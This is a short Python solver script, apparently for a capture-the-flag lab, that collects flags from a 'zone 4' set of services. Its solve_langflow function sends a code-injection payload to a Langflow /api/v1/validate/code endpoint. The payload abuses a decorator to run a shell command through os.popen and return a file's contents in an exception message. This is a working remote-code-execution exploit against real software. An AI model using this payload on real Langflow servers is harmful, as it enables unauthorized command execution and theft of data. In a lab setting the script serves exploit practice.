import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import base64
import io
import json
import re
import select
import socket
import struct
import time
import urllib.parse
import uuid
import zipfile


def solve_langflow():
    code = ("def d(f):\n"
            "    import os\n"
            "    raise Exception(os.popen('cat /answers/flag31').read())\n"
            "@d\n"
            "def g():\n"
            "    pass\n")
    st, r = gw_call(4, "l4-langflow", 7860, "/api/v1/validate/code", "POST",
                    {"Content-Type": "application/json"}, {"code": code})
    return find_flag(r)


def solve(meta):
    for m in sorted([x for x in meta if x["zone"] == 4 and not x["hidden"]
                     and x["kind"] not in BRANCH_KINDS],
                    key=lambda x: int(x["id"][4:])):
        solve_standard(4, m["svc"], m["id"], m["kind"], m["path"],
                       service_call(4, m["svc"]))
    if not C.TOKENS.get(5):
        C.reveal_for(4, *C.REVEAL_OF[4])
    f = solve_langflow()
    if f:
        C.RESULTS["flag31"] = f
